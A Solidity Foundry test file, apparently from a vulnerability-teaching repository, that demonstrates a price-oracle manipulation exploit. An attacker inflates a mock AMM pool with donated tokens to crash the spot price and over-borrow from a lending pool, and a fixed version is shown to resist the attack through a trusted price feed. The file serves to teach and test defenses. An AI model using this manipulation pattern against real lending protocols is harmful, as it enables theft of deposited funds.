// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../../vulnerabilities/oracle/MockERC20.sol";
import "../../vulnerabilities/oracle/SimpleLiquidityPool.sol";
import "../../vulnerabilities/oracle/NaiveOracle.sol";
import "../../vulnerabilities/oracle/LendingPool.sol";
import "../../vulnerabilities/oracle/MockPriceFeed.sol";
import "../../vulnerabilities/oracle/NaiveOracleFixed.sol";
import "../../vulnerabilities/oracle/LendingPoolFixed.sol";

contract OracleManipulationTest is Test {
    MockERC20 dvt;
    MockERC20 weth;
    SimpleLiquidityPool pool;
    NaiveOracle oracle;
    LendingPool lending;

    MockPriceFeed feed;
    NaiveOracleFixed oracleFixed;
    LendingPoolFixed lendingFixed;

    address attacker = address(0xBEEF);

    function setUp() public {
        dvt = new MockERC20("DamnValuableToken", "DVT");
        weth = new MockERC20("Wrapped Ether", "WETH");

        // Seed pool with 100_000 DVT : 100 WETH  => price = 0.001 WETH / DVT
        pool = new SimpleLiquidityPool(address(dvt), address(weth));
        dvt.mint(address(this), 100_000e18);
        weth.mint(address(this), 100e18);
        dvt.approve(address(pool), type(uint256).max);
        weth.approve(address(pool), type(uint256).max);
        pool.deposit(address(dvt), 100_000e18);
        pool.deposit(address(weth), 100e18);

        oracle = new NaiveOracle(address(pool));

        lending = new LendingPool(address(dvt), address(weth), address(oracle));
        // Lending pool has lots of DVT to lend
        dvt.mint(address(this), 1_000_000e18);
        dvt.approve(address(lending), type(uint256).max);
        lending.fundDVT(1_000_000e18);

        // Attacker balances
        dvt.mint(attacker, 900_000e18); // simulates flash liquidity
        weth.mint(attacker, 10e18);     // 10 WETH collateral
    }

    function test_OracleManipulationStealsDVT() public {
        // Pre: borrower cannot borrow 100k DVT with only 10 WETH at fair price
        vm.startPrank(attacker);
        weth.approve(address(lending), type(uint256).max);
        lending.depositCollateral(10e18);
        vm.expectRevert("insufficient collateral");
        lending.borrow(100_000e18);

        // Manipulate: donate huge DVT to pool to drop price
        dvt.transfer(address(pool), 900_000e18);

        // Now price ~ 100 / 1_000_000 = 0.0001 WETH/DVT, required collateral = 10 WETH
        lending.borrow(100_000e18);
        vm.stopPrank();

        assertEq(dvt.balanceOf(attacker), 100_000e18 - 0 /* borrowed added to attacker (he spent his 900k donation) */, "attacker holds borrowed DVT");
        assertEq(dvt.balanceOf(address(lending)) , 900_000e18, "lending pool paid out 100k");
    }

    function test_FixedOraclePreventsManipulation() public {
        // Trusted feed at 0.001 WETH per DVT
        feed = new MockPriceFeed(int256(1e15)); // 0.001 * 1e18
        oracleFixed = new NaiveOracleFixed(address(feed));
        lendingFixed = new LendingPoolFixed(address(dvt), address(weth), address(oracleFixed));

        // Fund fixed pool
        dvt.mint(address(this), 1_000_000e18);   // <-- add this line
        dvt.approve(address(lendingFixed), type(uint256).max);
        lendingFixed.fundDVT(1_000_000e18);

        vm.startPrank(attacker);
        weth.approve(address(lendingFixed), type(uint256).max);
        lendingFixed.depositCollateral(10e18);

        // Donate DVT to AMM still does nothing to trusted price
        dvt.transfer(address(pool), 900_000e18);

        vm.expectRevert("insufficient collateral");
        lendingFixed.borrow(100_000e18);
        vm.stopPrank();
    }
}
